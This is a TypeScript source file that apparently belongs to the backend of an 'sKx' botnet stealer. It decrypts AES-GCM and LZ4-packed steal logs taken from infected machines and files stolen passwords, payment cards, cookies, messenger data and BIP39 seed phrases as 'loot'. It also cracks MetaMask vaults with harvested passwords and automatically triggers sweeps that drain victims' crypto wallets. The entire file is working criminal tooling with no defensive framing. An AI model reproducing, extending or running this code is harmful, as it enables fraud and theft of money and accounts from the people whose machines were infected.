/**
 * sKx botnet stealer-log ingestion.
 *
 * Decodes the C2 steal store format:
 *   SKXE file: "SKXE" | u32 nsec | u32 body_len | 12-byte nonce | AES-256-GCM ct | 16-byte tag
 *   body:      [u16 nsec][ (u8 kind | u32 len | JSON array text) * nsec ]  (optionally SKXZ = LZ4 block)
 *
 * Sections: 1 passwords, 2 cards, 3 wallet files, 4 autofill, 5 cookies, 6 errors,
 * 7 files, 8 seeds (BIP39), 9 configs (WiFi/WinSCP/FileZilla/TOTP/CredMan/VPN/...),
 * 10 history, 11 notes, 12 screenshots, 13 sysinfo, 14 messengers.
 *
 * Passwords/configs become LOGIN loot, seeds become WALLET loot (+ a HarvestedSecret
 * mnemonic row that triggers the auto-check / auto-sweep pipeline), cards become OTHER
 * loot and the remaining sections are stored vault-encrypted as StealerArtifact rows.
 */
import { createDecipheriv, createHash } from "node:crypto";
import { validateMnemonic } from "@scure/bip39";
import { wordlist } from "@scure/bip39/wordlists/english.js";
import { prisma } from "../db";
import { accessFingerprint, sealBlob, sealSecret } from "../campaigns/vault";
import { maskCredential, recordCredential } from "./credentials";
import { triggerSweep } from "../wallets/sweep";
import { crackMetaMaskVaults, findMetaMaskVaults, type MetaMaskVault } from "./metamask-vault";

export const SKX_SECTION_NAMES: Record<number, string> = {
  1: "passwords",
  2: "cards",
  3: "wallet_files",
  4: "autofill",
  5: "cookies",
  6: "errors",
  7: "files",
  8: "seeds",
  9: "configs",
  10: "history",
  11: "notes",
  12: "screenshots",
  13: "sysinfo",
  14: "messengers",
};

export type SkxSection = { kind: number; name: string; text: string; items: Array<Record<string, unknown>> };

/** Raw LZ4 block decompressor (matches server/skxz.c). */
export function lz4Decompress(src: Uint8Array, expectedLen?: number): Buffer {
  const out: number[] = [];
  let ip = 0;
  const iend = src.length;
  while (ip < iend) {
    const token = src[ip++];
    let lit = token >> 4;
    if (lit === 15) {
      let b: number;
      do {
        if (ip >= iend) throw new Error("lz4: truncated literal length");
        b = src[ip++];
        lit += b;
      } while (b === 255);
    }
    if (ip + lit > iend) throw new Error("lz4: truncated literals");
    for (let i = 0; i < lit; i++) out.push(src[ip++]);
    if (ip >= iend) break;
    if (ip + 2 > iend) throw new Error("lz4: truncated offset");
    const off = src[ip] | (src[ip + 1] << 8);
    ip += 2;
    if (off === 0 || off > out.length) throw new Error("lz4: bad offset");
    let m = (token & 15) + 4;
    if ((token & 15) === 15) {
      let b: number;
      do {
        if (ip >= iend) throw new Error("lz4: truncated match length");
        b = src[ip++];
        m += b;
      } while (b === 255);
    }
    const from = out.length - off;
    for (let i = 0; i < m; i++) out.push(out[from + i]);
  }
  const buf = Buffer.from(out);
  if (expectedLen && buf.length !== expectedLen && buf.length > expectedLen) return buf.subarray(0, expectedLen);
  return buf;
}

/** Split section text into JSON objects (tolerates truncated/malformed arrays). */
export function parseSkxItems(text: string): Array<Record<string, unknown>> {
  const trimmed = text.trim();
  if (!trimmed) return [];
  try {
    const parsed = JSON.parse(trimmed) as unknown;
    if (Array.isArray(parsed)) return parsed.filter((v): v is Record<string, unknown> => !!v && typeof v === "object");
    if (parsed && typeof parsed === "object") return [parsed as Record<string, unknown>];
  } catch {
    /* fall through to object scanner */
  }
  const items: Array<Record<string, unknown>> = [];
  let i = 0;
  while (i < trimmed.length) {
    const start = trimmed.indexOf("{", i);
    if (start < 0) break;
    let depth = 1;
    let esc = false;
    let j = start + 1;
    for (; j < trimmed.length && depth > 0; j++) {
      const ch = trimmed[j];
      if (esc) { esc = false; continue; }
      if (ch === "\\") esc = true;
      else if (ch === "{") depth++;
      else if (ch === "}") depth--;
    }
    if (depth !== 0) break;
    try {
      const obj = JSON.parse(trimmed.slice(start, j)) as unknown;
      if (obj && typeof obj === "object") items.push(obj as Record<string, unknown>);
    } catch {
      /* skip malformed object */
    }
    i = j;
  }
  return items;
}

/** Parse the decrypted, decompressed steal body into sections. */
export function parseSkxBody(body: Buffer): { nsec: number; sections: SkxSection[] } {
  if (body.length < 2) return { nsec: 0, sections: [] };
  const nsec = body.readUInt16BE(0);
  let off = 2;
  const sections: SkxSection[] = [];
  for (let s = 0; s < nsec && off + 5 <= body.length; s++) {
    const kind = body[off];
    const len = body.readUInt32BE(off + 1);
    off += 5;
    if (off + len > body.length) break;
    const text = body.subarray(off, off + len).toString("utf8");
    off += len;
    sections.push({ kind, name: SKX_SECTION_NAMES[kind] ?? `kind${kind}`, text, items: parseSkxItems(text) });
  }
  return { nsec, sections };
}

/** Decode a raw steal file (SKXE encrypted, SKXZ compressed or legacy plaintext). */
export function decodeSkxSteal(buf: Buffer, key32: Buffer): { nsec: number; sections: SkxSection[] } {
  let body: Buffer;
  if (buf.length > 24 && buf.subarray(0, 4).toString("latin1") === "SKXE") {
    if (key32.length !== 32) throw new Error("steal.key must be 32 bytes");
    const bodyLen = buf.readUInt32BE(8);
    if (24 + bodyLen + 16 > buf.length) throw new Error("SKXE file truncated");
    const nonce = buf.subarray(12, 24);
    const ct = buf.subarray(24, 24 + bodyLen);
    const tag = buf.subarray(24 + bodyLen, 24 + bodyLen + 16);
    const decipher = createDecipheriv("aes-256-gcm", key32, nonce);
    decipher.setAuthTag(tag);
    body = Buffer.concat([decipher.update(ct), decipher.final()]);
  } else {
    body = buf;
  }
  if (body.length > 8 && body.subarray(0, 4).toString("latin1") === "SKXZ") {
    const rawLen = body.readUInt32BE(4);
    body = lz4Decompress(body.subarray(8), rawLen);
  }
  return parseSkxBody(body);
}

function hostFromUrl(raw: string): string {
  const s = raw.trim();
  if (!s) return "";
  try {
    return new URL(s.includes("://") ? s : `https://${s}`).hostname.replace(/^www\./i, "").slice(0, 120);
  } catch {
    return "";
  }
}

function str(v: unknown): string {
  return typeof v === "string" ? v.trim() : typeof v === "number" ? String(v) : "";
}

export type SkxImportResult = {
  botId: string;
  sections: number;
  logins: { imported: number; duplicates: number; skipped: number };
  configs: { imported: number; duplicates: number; skipped: number };
  cards: { imported: number; duplicates: number; skipped: number };
  seeds: { imported: number; duplicates: number; skipped: number; sweepIds: string[] };
  artifacts: { imported: number; duplicates: number; skipped: number };
  sweepTriggered: number;
};

const MAX_ARTIFACT_CHARS = 1_500_000;
const MAX_ITEMS_PER_SECTION = 8000;

/**
 * Import parsed sections for one bot steal into loot tables.
 * Idempotent: credentials dedupe by fingerprint, artifacts by content hash.
 */
export async function importSkxSections(
  userId: string,
  botIdInput: string,
  sections: Array<{ kind: number; text?: string; items?: Array<Record<string, unknown>> }>,
  opts: { runSweep?: boolean } = {},
): Promise<SkxImportResult> {
  const botId = botIdInput.replace(/[^A-Za-z0-9_.-]/g, "").slice(0, 80) || "unknown";
  const res: SkxImportResult = {
    botId,
    sections: sections.length,
    logins: { imported: 0, duplicates: 0, skipped: 0 },
    configs: { imported: 0, duplicates: 0, skipped: 0 },
    cards: { imported: 0, duplicates: 0, skipped: 0 },
    seeds: { imported: 0, duplicates: 0, skipped: 0, sweepIds: [] },
    artifacts: { imported: 0, duplicates: 0, skipped: 0 },
    sweepTriggered: 0,
  };
  const bump = (bucket: { imported: number; duplicates: number; skipped: number }, created: boolean) => {
    if (created) bucket.imported++;
    else bucket.duplicates++;
  };

  const artifactSeen = new Set<string>();
  const metaMaskPasswords: string[] = [];
  const metaMaskVaults: MetaMaskVault[] = [];
  const vaultKeys = new Set<string>();

  const importSeedPhrase = async (src: string, phrase: string) => {
    const sourceUrl = `skx://${botId}/seed/${encodeURIComponent(src)}`.slice(0, 2000);
    const created = await recordCredential({
      userId,
      kind: "WALLET",
      login: null,
      label: `BIP39 seed phrase (sKx ${src.split(/[\\/]/).filter(Boolean).pop()?.slice(0, 40) || botId})`,
      provider: "sKx seed",
      secret: phrase,
      masked: maskCredential(phrase),
      sourceUrl,
      sourceKind: "STEALER",
      sourceId: `skx:${botId}:seed`,
      preset: "stealer",
    });
    bump(res.seeds, created);
    const fingerprint = accessFingerprint("skx-seed", `${botId}:${src}`, phrase);
    const existing = await prisma.harvestedSecret.findUnique({ where: { userId_detectorId_fingerprint: { userId, detectorId: "mnemonic", fingerprint } }, select: { id: true } }).catch(() => null);
    let secretId = existing?.id ?? null;
    if (!secretId) {
      const row = await prisma.harvestedSecret.create({
        data: {
          userId,
          scanId: null,
          sourceUrl,
          detectorId: "mnemonic",
          provider: "sKx seed",
          label: `Seed phrase (sKx ${botId})`,
          type: "wallet",
          masked: maskCredential(phrase),
          fingerprint,
          ciphertext: sealSecret(phrase),
          validationStatus: "UNVALIDATED",
        },
        select: { id: true },
      });
      secretId = row.id;
    }
    if (secretId && !res.seeds.sweepIds.includes(secretId)) res.seeds.sweepIds.push(secretId);
  };

  for (const section of sections) {
    const items = (section.items ?? parseSkxItems(section.text ?? "")).slice(0, MAX_ITEMS_PER_SECTION);
    const kind = section.kind;

    if (kind === 1 || kind === 9) {
      const bucket = kind === 1 ? res.logins : res.configs;
      for (const it of items) {
        const browser = str(it.browser).toLowerCase();
        if (kind === 1 && browser === "seed") { bucket.skipped++; continue; }
        const url = str(it.url) || str(it.host) || str(it.path) || "";
        const login = str(it.user) || str(it.login) || str(it.name) || str(it.account) || "";
        const pass = str(it.pass) || str(it.password) || str(it.value) || str(it.secret) || "";
        if (!pass || pass.length > 8000) { bucket.skipped++; continue; }
        if (kind === 1 && !login) { bucket.skipped++; continue; }
        const app = str(it.app) || str(it.application) || "";
        const provider = (kind === 9 ? app || hostFromUrl(url) : hostFromUrl(url) || browser) || (kind === 9 ? "sKx config" : "sKx stealer");
        if (kind === 1 && /nkbihfbeogaeaoehlefnkodbefgpgknn|metamask/i.test(`${url} ${browser}`) && !metaMaskPasswords.includes(pass)) {
          metaMaskPasswords.push(pass);
        }
        try {
          const created = await recordCredential({
            userId,
            kind: "LOGIN",
            login: login || null,
            label: `${provider} ${kind === 9 ? "config" : "login"} (sKx stealer)`,
            provider: provider.slice(0, 80),
            secret: pass,
            masked: maskCredential(pass),
            sourceUrl: url ? (url.includes("://") ? url : `https://${url}`).slice(0, 2000) : `skx://${botId}/${kind === 9 ? "cfg" : "pass"}`,
            sourceKind: "STEALER",
            sourceId: `skx:${botId}`,
            preset: "stealer",
          });
          bump(bucket, created);
        } catch {
          bucket.skipped++;
        }
      }
      continue;
    }

    if (kind === 8) {
      for (const it of items) {
        const phrase = str(it.pass).toLowerCase().replace(/\s+/g, " ");
        if (!phrase || !validateMnemonic(phrase, wordlist)) { res.seeds.skipped++; continue; }
        const src = (str(it.url) || "seed").slice(0, 300);
        try {
          await importSeedPhrase(src, phrase);
        } catch (e) {
          res.seeds.skipped++;
          console.error("[skx] seed import:", e instanceof Error ? e.message : e);
        }
      }
      continue;
    }

    if (kind === 2) {
      for (const it of items) {
        const number = str(it.number).replace(/\s+/g, "");
        const name = str(it.name);
        const expiry = str(it.expiry);
        if (!number) { res.cards.skipped++; continue; }
        try {
          const created = await recordCredential({
            userId,
            kind: "OTHER",
            login: name || null,
            label: `Card ${str(it.browser) || "card"} exp ${expiry || "?"}`.slice(0, 120),
            provider: "Card",
            secret: number,
            masked: `•••• ${number.slice(-4)}`,
            sourceUrl: `skx://${botId}/card`,
            sourceKind: "STEALER",
            sourceId: `skx:${botId}:card`,
            preset: "stealer",
          });
          bump(res.cards, created);
        } catch {
          res.cards.skipped++;
        }
      }
      continue;
    }

    // Everything else → vault-encrypted artifacts.
    const sectionName = SKX_SECTION_NAMES[kind] ?? `kind${kind}`;
    const existingRows = await prisma.stealerArtifact
      .findMany({ where: { userId, botId, sectionKind: kind }, select: { fingerprint: true } })
      .catch(() => [] as Array<{ fingerprint: string }>);
    for (const row of existingRows) artifactSeen.add(`${kind}:${row.fingerprint}`);
    const fresh: Array<{ id: string; userId: string; botId: string; sectionKind: number; sectionName: string; name: string; size: number; dataCipher: string; fingerprint: string }> = [];
    for (const it of items) {
      const name = (str(it.wallet) || str(it.browser) || str(it.file) || str(it.path) || str(it.host) || sectionName).slice(0, 200);
      let payload: string;
      if (typeof it.data_b64 === "string" && it.data_b64) payload = `b64:${it.data_b64}`;
      else if (typeof it.data === "string" && it.data) payload = it.data;
      else payload = JSON.stringify(it);
      if (!payload || payload.length > MAX_ARTIFACT_CHARS) { res.artifacts.skipped++; continue; }
      if (kind === 3 || kind === 7) {
        // Wallet/files sections may hold a MetaMask vault (LevelDB / encrypted blob).
        const text = payload.startsWith("b64:") ? Buffer.from(payload.slice(4), "base64").toString("latin1") : payload;
        if (text.includes('"keyMetadata"') && text.includes('"salt"')) {
          for (const vault of findMetaMaskVaults(text)) {
            if (!vaultKeys.has(vault.key)) {
              vaultKeys.add(vault.key);
              metaMaskVaults.push(vault);
            }
          }
        }
      }
      const fingerprint = createHash("sha256").update(`${kind}\0${name}\0`).update(payload).digest("hex").slice(0, 32);
      const cacheKey = `${kind}:${fingerprint}`;
      if (artifactSeen.has(cacheKey)) { res.artifacts.duplicates++; continue; }
      artifactSeen.add(cacheKey);
      try {
        fresh.push({ id: `art${createHash("sha256").update(`${userId}:${botId}:${kind}:${fingerprint}`).digest("hex").slice(0, 22)}`, userId, botId, sectionKind: kind, sectionName, name, size: payload.length, dataCipher: sealBlob(payload), fingerprint });
      } catch {
        res.artifacts.skipped++;
      }
    }
    // Batched INSERT OR IGNORE keeps large steals fast and idempotent.
    for (let i = 0; i < fresh.length; i += 200) {
      const chunk = fresh.slice(i, i + 200);
      try {
        const results = await prisma.$transaction(
          chunk.map((d) =>
            prisma.$executeRawUnsafe(
              'INSERT OR IGNORE INTO "StealerArtifact" ("id","userId","botId","sectionKind","sectionName","name","size","dataCipher","fingerprint") VALUES (?,?,?,?,?,?,?,?,?)',
              d.id, d.userId, d.botId, d.sectionKind, d.sectionName, d.name, d.size, d.dataCipher, d.fingerprint,
            ),
          ),
        );
        for (const n of results) {
          if (Number(n) > 0) res.artifacts.imported++;
          else res.artifacts.duplicates++;
        }
      } catch {
        res.artifacts.skipped += chunk.length;
      }
    }
  }

  // MetaMask vault recovery: vault blob (wallet_files/files) + MetaMask password (passwords)
  if (metaMaskVaults.length && metaMaskPasswords.length) {
    const cracked = crackMetaMaskVaults(metaMaskVaults, metaMaskPasswords, 30);
    for (const hit of cracked) {
      try {
        await importSeedPhrase(`metamask-vault/${hit.vault.key.slice(0, 16)}`, hit.mnemonic);
      } catch (e) {
        res.seeds.skipped++;
        console.error("[skx] vault seed import:", e instanceof Error ? e.message : e);
      }
    }
  }

  if (opts.runSweep !== false) {
    for (const secretId of res.seeds.sweepIds.slice(0, 50)) {
      triggerSweep(userId, secretId);
      res.sweepTriggered++;
    }
  }
  return res;
}
